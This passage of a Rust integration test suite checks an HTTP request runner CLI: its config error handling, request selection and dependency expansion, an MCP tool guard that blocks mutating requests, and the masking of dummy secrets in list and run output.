        ("unknown-key", "[secrets]\nother = \"x\"\n", "unknown field"),
        ("malformed", "[secrets\n", "failed to parse config"),
    ] {
        let case_dir = dir.path().join(format!("bad-{label}"));
        fs::create_dir_all(&case_dir).unwrap();
        fs::write(case_dir.join("suzi.toml"), config).unwrap();
        fs::write(
            case_dir.join("good.http"),
            "GET https://example.invalid/plain\n",
        )
        .unwrap();
        let before = server.request_count();
        let out = suzi(&case_dir, &["run", "good.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{label} stderr: {}",
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "{label} stdout: {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains("error:"), "{label} stderr: {err}");
        assert!(err.contains("suzi.toml"), "{label} stderr: {err}");
        assert!(err.contains(expected), "{label} stderr: {err}");
        assert_eq!(server.request_count(), before, "{label} sent a request");

        let out = suzi(&case_dir, &["secret", "list"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{label} list stderr: {}",
            stderr(&out)
        );
        assert!(
            stdout(&out).is_empty(),
            "{label} list stdout: {}",
            stdout(&out)
        );

        let out = suzi_piped(
            &case_dir,
            &["secret", "set", "api_token"],
            "never-store-value-555\n",
        );
        assert_eq!(
            out.status.code(),
            Some(2),
            "{label} set stderr: {}",
            stderr(&out)
        );
        assert!(
            stdout(&out).is_empty(),
            "{label} set stdout: {}",
            stdout(&out)
        );
        assert!(!stdout(&out).contains("never-store-value-555"));
        assert!(!stderr(&out).contains("never-store-value-555"));

        let out = suzi(&case_dir, &["secret", "rm", "api_token"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{label} rm stderr: {}",
            stderr(&out)
        );
        assert!(
            stdout(&out).is_empty(),
            "{label} rm stdout: {}",
            stdout(&out)
        );
        assert!(!case_dir.join(".suzi").exists(), "{label} created .suzi");
    }
}

#[test]
fn config_applies_to_record_and_replay_without_network() {
    let dir = TestDir::new("config-replay");
    let server = TestServer::start();
    dir.write(
        "suzi.toml",
        &format!(
            r#"[environments.dev]
env_file = "dev.env"
base_url = "{}"
SUZI_IT_REPLAY_VALUE = "cfg-replay-value"
"#,
            server.base()
        ),
    );
    dir.write("dev.env", "SUZI_SECRET_API_TOKEN=cfg-replay-secret-8e2b\n");
    dir.write(
        "replay.http",
        "# @assert status == 200\nGET {{base_url}}/redact-echo?x={{SUZI_IT_REPLAY_VALUE}}&t={{secret:api_token}}\n",
    );

    let record = suzi(
        dir.path(),
        &[
            "run",
            "replay.http",
            "--env",
            "dev",
            "--record",
            "fixtures",
            "--json",
        ],
    );
    assert_eq!(record.status.code(), Some(0), "stderr: {}", stderr(&record));
    let record_text = stdout(&record);
    assert!(record_text.contains("x=cfg-replay-value"), "{record_text}");
    assert!(!record_text.contains("cfg-replay-secret-8e2b"));
    assert_eq!(server.request_count(), 1);

    let replay = suzi(
        dir.path(),
        &[
            "run",
            "replay.http",
            "--env",
            "dev",
            "--replay",
            "fixtures",
            "--json",
        ],
    );
    assert_eq!(
        replay.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&replay),
        stderr(&replay)
    );
    let replay_text = stdout(&replay);
    let doc = json(&replay);
    assert_eq!(doc["results"][0]["status"], 200);
    let url = doc["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("x=cfg-replay-value"), "{url}");
    assert!(url.contains("t=***"), "{url}");
    assert!(!replay_text.contains("cfg-replay-secret-8e2b"));
    assert_eq!(server.request_count(), 1);

    dir.write("bad.toml", "[defaults]\nbogus = 1\n");
    let bad = suzi(
        dir.path(),
        &[
            "run",
            "replay.http",
            "--env",
            "dev",
            "--replay",
            "fixtures",
            "--config",
            "bad.toml",
            "--json",
        ],
    );
    assert_eq!(bad.status.code(), Some(2), "stderr: {}", stderr(&bad));
    assert!(stdout(&bad).is_empty(), "{}", stdout(&bad));
    assert_eq!(server.request_count(), 1);
}

#[test]
fn selection_filters_by_tags_and_requests_and_no_match_is_config_error() {
    let dir = TestDir::new("selection");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "suite.http",
        &format!(
            "\
# @name login
# @tag smoke
# @tag auth
GET {base}/status/200

###
# @name users
# @tag smoke
GET {base}/status/200

###
# @name admin
# @tag auth
GET {base}/status/200

###
# @name health
GET {base}/status/200
"
        ),
    );

    let out = suzi(dir.path(), &["run", "suite.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 4, "passed": 4, "failed": 0})
    );
    assert_eq!(server.request_count(), 4);

    let cases: &[(&[&str], &[&str])] = &[
        (&["--tag", "smoke"], &["login", "users"]),
        (
            &["--tag", "smoke", "--tag", "auth"],
            &["login", "users", "admin"],
        ),
        (
            &["--request", "login", "--request", "admin"],
            &["login", "admin"],
        ),
        (
            &["--tag", "smoke", "--request", "login", "--request", "admin"],
            &["login"],
        ),
    ];
    let mut expected_hits = 4;
    for (flags, expected) in cases.iter().copied() {
        let mut args = vec!["run", "suite.http", "--json"];
        args.extend_from_slice(flags);
        let out = suzi(dir.path(), &args);
        assert_eq!(
            out.status.code(),
            Some(0),
            "{flags:?} stderr: {}",
            stderr(&out)
        );
        let doc = json(&out);
        let names: Vec<&str> = doc["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|result| result["name"].as_str().unwrap())
            .collect();
        assert_eq!(names.as_slice(), expected, "{flags:?}");
        expected_hits += expected.len();
        assert_eq!(server.request_count(), expected_hits, "{flags:?}");
    }

    let before = server.request_count();
    let out = suzi(
        dir.path(),
        &[
            "run",
            "suite.http",
            "--tag",
            "smoke",
            "--request",
            "admin",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    let err = stderr(&out);
    assert!(err.contains("--tag `smoke`"), "{err}");
    assert!(err.contains("--request `admin`"), "{err}");
    assert_eq!(server.request_count(), before);

    let out = suzi(dir.path(), &["run", "suite.http", "--tag", "missing"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(stderr(&out).contains("--tag `missing`"), "{}", stderr(&out));
    assert_eq!(server.request_count(), before);
}

#[test]
fn selection_parse_errors_abort_before_network_and_list_errors() {
    let dir = TestDir::new("selectionparse");
    let server = TestServer::start();
    let base = server.base();
    dir.write("good.http", &format!("# @tag ok\nGET {base}/status/200\n"));
    dir.write(
        "bad.http",
        &format!("# @tag bad tag\nGET {base}/status/200\n"),
    );

    let out = suzi(dir.path(), &["run", ".", "--tag", "ok", "--json"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    let err = stderr(&out);
    assert!(err.contains("bad.http:1:"), "{err}");
    assert!(err.contains("@tag"), "{err}");
    assert_eq!(server.request_count(), 0);

    let out = suzi(dir.path(), &["list", ".", "--tag", "ok", "--json"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(stderr(&out).contains("bad.http:1:"), "{}", stderr(&out));
    assert_eq!(server.request_count(), 0);
}

#[test]
fn selection_does_not_autorun_capture_dependencies() {
    let dir = TestDir::new("selectioncapture");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "chain.http",
        &format!(
            "\
# @name login
# @capture token = jsonpath $.access_token
POST {base}/login

{{}}
###
# @name me
GET {base}/me?token={{{{token}}}}
"
        ),
    );

    let out = suzi(
        dir.path(),
        &["run", "chain.http", "--request", "me", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(doc["results"][0]["name"], "me");
    let err = doc["results"][0]["error"].as_str().unwrap();
    assert!(err.contains("missing variable `token`"), "{err}");
    assert_eq!(server.request_count(), 0);
}

#[test]
fn selection_with_deps_prepends_transitive_producers_warns_and_redacts() {
    let dir = TestDir::new("withdeps");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "chain.http",
        &format!(
            "\
# @name login
# @capture token = jsonpath $.access_token
POST {base}/login
Content-Type: application/json

{{}}
###
# @name profile
# @capture user_id = jsonpath $.data.id
GET {base}/me
Authorization: Bearer {{{{token}}}}
###
# @name get-users
# @assert jsonpath $.data.id == \"u1\"
GET {base}/me?user={{{{user_id}}}}&token={{{{token}}}}
Authorization: Bearer {{{{token}}}}
"
        ),
    );

    let default_out = suzi(
        dir.path(),
        &["run", "chain.http", "--request", "get-users", "--json"],
    );
    assert_eq!(
        default_out.status.code(),
        Some(1),
        "stderr: {}",
        stderr(&default_out)
    );
    let default_doc = json(&default_out);
    assert_eq!(default_doc["summary"]["total"], 1);
    assert_eq!(default_doc["results"][0]["name"], "get-users");
    assert!(
        default_doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("missing variable `user_id`")
    );
    assert!(default_doc.get("warnings").is_none());
    assert_eq!(server.request_count(), 0);

    let dry_out = suzi(
        dir.path(),
        &[
            "run",
            "chain.http",
            "--request",
            "get-users",
            "--with-deps",
            "--dry-run",
            "--json",
        ],
    );
    assert_eq!(
        dry_out.status.code(),
        Some(1),
        "stderr: {}",
        stderr(&dry_out)
    );
    let dry_doc = json(&dry_out);
    let names: Vec<&str> = dry_doc["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| result["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["login", "profile", "get-users"]);
    assert_eq!(
        dry_doc["summary"],
        serde_json::json!({"total": 3, "passed": 1, "failed": 2})
    );
    assert!(
        dry_doc["warnings"][0]
            .as_str()
            .unwrap()
            .contains("potentially mutating request `login` (method POST)")
    );
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "chain.http",
            "--request",
            "get-users",
            "--with-deps",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let names: Vec<&str> = doc["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| result["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["login", "profile", "get-users"]);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 3, "passed": 3, "failed": 0})
    );
    assert_eq!(doc["warnings"].as_array().unwrap().len(), 1);
    assert!(
        doc["warnings"][0]
            .as_str()
            .unwrap()
            .contains("potentially mutating request `login` (method POST)")
    );
    assert_eq!(server.request_count(), 3);
    let recorded = server.requests();
    assert_eq!(recorded[1].target, "/me");
    assert_eq!(
        recorded[1].headers.get("authorization").map(String::as_str),
        Some("Bearer tok-secret-9f3a")
    );
    assert_eq!(
        recorded[2].headers.get("authorization").map(String::as_str),
        Some("Bearer tok-secret-9f3a")
    );
    assert!(recorded[2].target.contains("user=u1"));
    assert!(recorded[2].target.contains("token=tok-secret-9f3a"));
    let profile_body = doc["results"][1]["response"]["body"].as_str().unwrap();
    assert!(profile_body.contains("Bearer ***"), "{profile_body}");
    let users_body = doc["results"][2]["response"]["body"].as_str().unwrap();
    assert!(users_body.contains("\"id\":\"***\""), "{users_body}");
    let combined = format!("{}{}{}", stdout(&out), stderr(&out), doc);
    assert!(!combined.contains("tok-secret-9f3a"));

    let human_out = suzi(
        dir.path(),
        &["run", "chain.http", "--request", "get-users", "--with-deps"],
    );
    assert_eq!(
        human_out.status.code(),
        Some(0),
        "stderr: {}",
        stderr(&human_out)
    );
    let human = stdout(&human_out);
    assert!(
        human.contains(
            "WARN  dependency expansion added potentially mutating request `login` (method POST) in `chain.http`"
        ),
        "{human}"
    );
    assert!(human.contains("Summary: 3 passed, 0 failed, 3 total"));
    assert!(!format!("{human}{}", stderr(&human_out)).contains("tok-secret-9f3a"));
    assert_eq!(server.request_count(), 6);
}

#[test]
fn selection_with_deps_fails_closed_on_cross_file_and_unresolvable_producers() {
    let dir = TestDir::new("withdeps-cross");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "a.http",
        &format!("# @name login\n# @capture token = jsonpath $.access_token\nPOST {base}/login\n"),
    );
    dir.write(
        "b.http",
        &format!("# @name get-users\nGET {base}/me?token={{{{token}}}}\n"),
    );

    let cross = suzi(
        dir.path(),
        &[
            "run",
            ".",
            "--request",
            "get-users",
            "--with-deps",
            "--json",
        ],
    );
    assert_eq!(cross.status.code(), Some(2), "stderr: {}", stderr(&cross));
    let cross_err = stderr(&cross);
    assert!(cross_err.contains("another file"), "{cross_err}");
    assert!(cross_err.contains("a.http"), "{cross_err}");
    assert!(cross_err.contains("cross file boundaries"), "{cross_err}");
    assert!(stdout(&cross).is_empty());
    assert_eq!(server.request_count(), 0);

    let dir = TestDir::new("withdeps-unresolved");
    dir.write(
        "later.http",
        &format!(
            "# @name get-users\nGET {base}/me?token={{{{token}}}}\n\
             ###\n# @name login\n# @capture token = jsonpath $.access_token\nPOST {base}/login\n"
        ),
    );
    dir.write(
        "self.http",
        &format!(
            "# @name weird\n# @capture token = jsonpath $.access_token\nGET {base}/me?token={{{{token}}}}\n"
        ),
    );
    dir.write(
        "cycle.http",
        &format!(
            "# @name first\n# @capture a = jsonpath $.access_token\nGET {base}/me?b={{{{b}}}}\n\
             ###\n# @name second\n# @capture b = jsonpath $.data.id\nGET {base}/me?a={{{{a}}}}\n"
        ),
    );
    dir.write(
        "external.http",
        &format!("# @name external\nGET {base}/me?q={{{{external_var}}}}\n"),
    );

    let later = suzi(
        dir.path(),
        &["run", "later.http", "--request", "get-users", "--with-deps"],
    );
    assert_eq!(later.status.code(), Some(2), "stderr: {}", stderr(&later));
    let later_err = stderr(&later);
    assert!(later_err.contains("only occurs later"), "{later_err}");
    assert!(later_err.contains("login"), "{later_err}");
    assert!(later_err.contains("reorder"), "{later_err}");

    let cycle = suzi(
        dir.path(),
        &["run", "cycle.http", "--request", "second", "--with-deps"],
    );
    assert_eq!(cycle.status.code(), Some(2), "stderr: {}", stderr(&cycle));
    let cycle_err = stderr(&cycle);
    assert!(cycle_err.contains("only occurs later"), "{cycle_err}");
    assert!(cycle_err.contains("dependency ordering conflict or cycle"));

    let self_cycle = suzi(
        dir.path(),
        &["run", "self.http", "--request", "weird", "--with-deps"],
    );
    assert_eq!(
        self_cycle.status.code(),
        Some(2),
        "stderr: {}",
        stderr(&self_cycle)
    );
    let self_err = stderr(&self_cycle);
    assert!(
        self_err.contains("cannot consume a capture it produces itself"),
        "{self_err}"
    );
    assert!(stdout(&self_cycle).is_empty());
    assert_eq!(server.request_count(), 0);

    let external = suzi(
        dir.path(),
        &[
            "run",
            "external.http",
            "--request",
            "external",
            "--with-deps",
            "--json",
        ],
    );
    assert_eq!(
        external.status.code(),
        Some(1),
        "stderr: {}",
        stderr(&external)
    );
    let external_doc = json(&external);
    assert_eq!(external_doc["summary"]["total"], 1);
    assert!(
        external_doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("missing variable `external_var`")
    );
    assert!(external_doc.get("warnings").is_none());
    assert_eq!(server.request_count(), 0);
}

#[test]
fn mcp_with_deps_surfaces_warnings_respects_mutation_guard_and_keeps_default() {
    let dir = TestDir::new("mcpdeps");
    let server = TestServer::start();
    let base = server.base();
    let file = dir.write(
        "chain.http",
        &format!(
            "\
# @name login
# @capture token = jsonpath $.access_token
POST {base}/login
Content-Type: application/json

{{}}
###
# @name get-users
GET {base}/me
Authorization: Bearer {{{{token}}}}
"
        ),
    );
    let pattern = file.display().to_string().replace('\\', "/");
    let input = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {
                "pattern": pattern,
                "request": ["get-users"],
                "with_deps": true,
                "dry_run": true
            }}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {
                "pattern": pattern,
                "request": ["get-users"],
                "with_deps": true
            }}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {
                "pattern": pattern,
                "request": ["get-users"],
                "with_deps": true,
                "allow_mutating": true
            }}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {
                "pattern": pattern,
                "request": ["get-users"],
                "dry_run": true
            }}
        }),
    );

    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let dry_call = &responses[&1]["result"];
    assert_eq!(dry_call["isError"], false, "{dry_call}");
    let dry: Value =
        serde_json::from_str(dry_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(dry["summary"]["total"], 2);
    let dry_names: Vec<&str> = dry["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| result["name"].as_str().unwrap())
        .collect();
    assert_eq!(dry_names, ["login", "get-users"]);
    assert!(
        dry["warnings"][0]
            .as_str()
            .unwrap()
            .contains("potentially mutating request `login` (method POST)")
    );

    let guarded = &responses[&2]["result"];
    assert_eq!(guarded["isError"], true, "{guarded}");
    let guarded_text = guarded["content"][0]["text"].as_str().unwrap();
    assert!(
        guarded_text.contains("live non-GET request `login` (POST) is blocked"),
        "{guarded_text}"
    );
    assert!(
        guarded_text.contains("allow_mutating=true"),
        "{guarded_text}"
    );

    let live_call = &responses[&3]["result"];
    assert_eq!(live_call["isError"], false, "{live_call}");
    let live: Value =
        serde_json::from_str(live_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        live["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    assert_eq!(live["results"][1]["name"], "get-users");
    assert!(
        live["warnings"][0]
            .as_str()
            .unwrap()
            .contains("potentially mutating request `login` (method POST)")
    );
    assert!(
        live["results"][1]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("Bearer ***")
    );
    assert_eq!(server.request_count(), 2);

    let default_call = &responses[&4]["result"];
    assert_eq!(default_call["isError"], false, "{default_call}");
    let default: Value =
        serde_json::from_str(default_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        default["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(default["results"][0]["name"], "get-users");
    assert!(
        default["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("missing variable `token`")
    );
    assert!(default.get("warnings").is_none());
    assert_eq!(server.request_count(), 2);

    let combined = format!("{stdout_text}{stderr_text}");
    assert!(!combined.contains("tok-secret-9f3a"));
}

#[test]
fn list_json_human_masking_filters_and_no_match() {
    let dir = TestDir::new("listcmd");
    dir.write(
        "api.http",
        "\
@base = http://localhost:3000
# @name login
# @tag smoke
# @tag auth
POST {{base}}/login?token={{secret:api_token}}&other={{not_secret}}
X-Token: {{secret: api_token }}
Content-Type: application/json

{\"user\":\"me\"}

###
# @name health
GET {{base}}/health
",
    );

    let out = suzi(dir.path(), &["list", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let items = doc.as_array().unwrap();
    assert_eq!(items.len(), 2);
    assert_eq!(items[0].as_object().unwrap().len(), 5);
    assert_eq!(items[0]["file"], "api.http");
    assert_eq!(items[0]["name"], "login");
    assert_eq!(items[0]["method"], "POST");
    assert_eq!(
        items[0]["url"],
        "{{base}}/login?token=***&other={{not_secret}}"
    );
    assert_eq!(items[0]["tags"], serde_json::json!(["smoke", "auth"]));
    assert_eq!(items[1]["file"], "api.http");
    assert_eq!(items[1]["name"], "health");
    assert_eq!(items[1]["method"], "GET");
    assert_eq!(items[1]["url"], "{{base}}/health");
    assert_eq!(items[1]["tags"], serde_json::json!([]));
    assert!(!stdout(&out).contains("api_token"));

    let out = suzi(dir.path(), &["list", "api.http"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(
        stdout(&out),
        "api.http  login  POST  {{base}}/login?token=***&other={{not_secret}}  tags=smoke,auth\napi.http  health  GET  {{base}}/health\n"
    );

    let out = suzi(dir.path(), &["list", "--tag", "smoke", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let items = doc.as_array().unwrap();
    assert_eq!(items.len(), 1);
    assert_eq!(items[0]["name"], "login");

    let out = suzi(dir.path(), &["list", "api.http", "--request", "health"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "api.http  health  GET  {{base}}/health\n");

    let out = suzi(dir.path(), &["list", "api.http", "--tag", "nope", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out).trim(), "[]");

    let out = suzi(
        dir.path(),
        &["list", "api.http", "--tag", "auth", "--request", "health"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "");

    let out = suzi(dir.path(), &["list", "missing.http", "--json"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(stderr(&out).contains("path not found"), "{}", stderr(&out));

    fs::create_dir_all(dir.path().join("empty")).unwrap();
    let out = suzi(dir.path(), &["list", "empty"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(stderr(&out).contains("no .http files"), "{}", stderr(&out));
}

#[test]
fn list_detailed_json_exposes_masked_metadata_and_preserves_plain_list() {
    let dir = TestDir::new("listdetailed");
    dir.write(
        "detail.http",
        "\
@base = http://example.test
@file_var = from-file

# @name login
# @tag smoke
# @tag auth
# @assert status == 200
# @assert body contains \"{{secret:api_token}}\"
# @capture token = jsonpath $.token
# @capture session_id = header X-Session
# @timeout 12
# @redirects 3
# @retry 3 delay=2s backoff=2
# @oauth client_credentials http://auth.example/token client_id=cli client_secret={{secret:oauth_secret}} scope=read
# @download out.bin
POST {{base}}/login?token={{secret:api_token}}&file={{file_var}}
Authorization: Bearer {{secret:api_token}}
X-Plain: {{plain_env}}
Content-Type: application/json

{\"user\":\"{{username}}\",\"token\":\"{{secret:api_token}}\"}

###
# @name form
# @tag upload
# @form-field note={{form_note}}
# @form-file avatar=avatar.png
# @assert jsonpath $.ok == true
POST {{base}}/form
Content-Type: multipart/form-data

###
# @name file
# @assert header Content-Type == application/json
# @body-file payload.json
GET {{base}}/payload?key={{secret:upload_key}}
Content-Type: application/json

###
# @name graph
# @graphql
# @graphql-variables {\"id\":\"{{graph_id}}\"}
# @graphql-operation GetItem
POST {{base}}/graphql
Content-Type: application/json

query GetItem($id: ID!) { item(id: $id) { id } }

###
# @name plain
GET {{base}}/plain?access={{ secret:api_token }}
",
    );

    let envs = [
        ("SUZI_SECRET_API_TOKEN", "raw-detail-secret-xyz"),
        ("SUZI_SECRET_OAUTH_SECRET", "raw-oauth-secret-xyz"),
        ("PLAIN_ENV", "plain-secret-value"),
    ];
    let out = suzi_with_env(
        dir.path(),
        &["list", "detail.http", "--detailed", "--json"],
        &envs,
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let items = doc.as_array().unwrap();
    assert_eq!(items.len(), 5);
    assert_eq!(
        items[0],
        serde_json::json!({
            "file": "detail.http",
            "index": 1,
            "name": "login",
            "method": "POST",
            "url": "{{base}}/login?token=***&file={{file_var}}",
            "tags": ["smoke", "auth"],
            "headers": [
                {"name": "Authorization", "value": "Bearer ***"},
                {"name": "X-Plain", "value": "{{plain_env}}"},
                {"name": "Content-Type", "value": "application/json"}
            ],
            "body_type": "json",
            "body_template": "{\"user\":\"{{username}}\",\"token\":\"***\"}",
            "required_variables": [
                {"name": "api_token", "secret": true},
                {"name": "base", "secret": false},
                {"name": "file_var", "secret": false},
                {"name": "oauth_secret", "secret": true},
                {"name": "plain_env", "secret": false},
                {"name": "username", "secret": false}
            ],
            "provided_variables": [
                {"name": "base", "source": "file"},
                {"name": "file_var", "source": "file"},
                {"name": "session_id", "source": "capture"},
                {"name": "token", "source": "capture"}
            ],
            "requires": ["plain_env", "username"],
            "provides": ["session_id", "token"],
            "assertions": [
                {"expr": "status == 200"},
                {"expr": "body contains \"***\""}
            ],
            "captures": [
                {"name": "token", "kind": "jsonpath", "expr": "$.token"},
                {"name": "session_id", "kind": "header", "expr": "X-Session"}
            ],
            "oauth": {
                "flow": "client_credentials",
                "token_url": "http://auth.example/token",
                "client_id": "cli",
                "client_secret": "***",
                "scope": "read"
            },
            "auth": null,
            "graphql": null,
            "form": [],
            "download": "out.bin",
            "stream": false,
            "body_file": null,
            "timeout": 12,
            "redirects": 3,
            "retry": {"attempts": 3, "delay_ms": 2000, "backoff": 2},
            "poll": null,
            "mutating": true
        })
    );
    assert_eq!(items[1]["index"], 2);
    assert_eq!(items[1]["name"], "form");
    assert_eq!(items[1]["body_type"], "form");
    assert_eq!(items[1]["body_template"], Value::Null);
    assert_eq!(items[1]["mutating"], true);
    assert_eq!(
        items[1]["required_variables"],
        serde_json::json!([
            {"name": "base", "secret": false},
            {"name": "form_note", "secret": false}
        ])
    );
    assert_eq!(
        items[1]["form"],
        serde_json::json!([
            {"kind": "field", "name": "note", "value": "{{form_note}}"},
            {"kind": "file", "name": "avatar", "path": "avatar.png"}
        ])
    );
    assert_eq!(
        items[1]["assertions"],
        serde_json::json!([{"expr": "jsonpath $.ok == true"}])
    );
    assert_eq!(items[2]["body_type"], "body_file");
    assert_eq!(items[2]["body_file"], "payload.json");
    assert_eq!(items[2]["mutating"], false);
    assert_eq!(items[2]["url"], "{{base}}/payload?key=***");
    assert_eq!(
        items[2]["required_variables"],
        serde_json::json!([
            {"name": "base", "secret": false},
            {"name": "upload_key", "secret": true}
        ])
    );
    assert_eq!(items[3]["body_type"], "graphql");
    assert_eq!(
        items[3]["body_template"],
        "query GetItem($id: ID!) { item(id: $id) { id } }"
    );
    assert_eq!(
        items[3]["graphql"],
        serde_json::json!({
            "variables": "{\"id\":\"{{graph_id}}\"}",
            "operation": "GetItem"
        })
    );
    assert!(items[3]["oauth"].is_null());
    assert_eq!(items[3]["mutating"], true);
    assert_eq!(items[4]["name"], "plain");
    assert_eq!(items[4]["index"], 5);
    assert_eq!(items[4]["body_type"], "none");
    assert_eq!(items[4]["url"], "{{base}}/plain?access=***");
    assert_eq!(items[4]["mutating"], false);
    assert_eq!(items[4]["oauth"], Value::Null);
    assert_eq!(items[4]["graphql"], Value::Null);
    assert_eq!(items[4]["download"], Value::Null);
    assert_eq!(items[4]["timeout"], Value::Null);

    let text = stdout(&out);
    for raw in [
        "raw-detail-secret-xyz",
        "raw-oauth-secret-xyz",
        "plain-secret-value",
    ] {
        assert!(!text.contains(raw), "raw value leaked: {raw}");
    }

    let out = suzi_with_env(
        dir.path(),
        &[
            "list",
            "detail.http",
            "--detailed",
            "--json",
            "--tag",
            "smoke",
            "--request",
            "login",
        ],
        &envs,
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let filtered = json(&out);
    assert_eq!(filtered.as_array().unwrap().len(), 1);
    assert_eq!(filtered[0]["name"], "login");
    assert_eq!(filtered[0]["index"], 1);

    let plain = suzi_with_env(dir.path(), &["list", "detail.http", "--json"], &envs);
    assert_eq!(plain.status.code(), Some(0), "stderr: {}", stderr(&plain));
    let legacy = json(&plain);
    assert_eq!(legacy[0].as_object().unwrap().len(), 5);
    assert_eq!(
        legacy[0]["url"],
        "{{base}}/login?token=***&file={{file_var}}"
    );

    let out = suzi_with_env(dir.path(), &["list", "detail.http", "--detailed"], &envs);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty());
}

#[test]
fn user_redaction_config_rules_packs_and_variables_hide_custom_values() {
    let dir = TestDir::new("redact-config");
    let server = TestServer::start();
    dir.write(
        "suzi.toml",
        r#"
[redact]
keys = ["pin", "iban", "*_passcode"]
headers = ["X-Acme-*"]
variables = ["customer_email"]
packs = ["pii"]

[[redact.rules]]
name = "acme-key"
pattern = "acme_[a-z0-9]{32}"

[[redact.rules]]
name = "national-id"
jsonpath = "$.customer.national_id"

[environments.dev]
customer_email = "customer.secret-991"
"#,
    );
    dir.write(
        "api.http",
        &format!(
            "GET {}/redact-config?email={{{{customer_email}}}}\n",
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &[
            "run",
            "api.http",
            "--env",
            "dev",
            "--json",
            "--body-limit",
            "full",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let rendered = stdout(&out) + &stderr(&out);
    for secret in [
        "7777",
        "p-42",
        "GB82WEST12345698765432",
        "NID-88",
        "acme_abcdefghijklmnopqrstuvwxyz012345",
        "ops@example.test",
        "4111 1111 1111 1111",
        "header-session-abc123",
        "customer.secret-991",
    ] {
        assert!(!rendered.contains(secret), "configured redaction leaked");
    }
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let body: Value =
        serde_json::from_str(document["results"][0]["response"]["body"].as_str().unwrap()).unwrap();
    for hidden in [
        "pin",
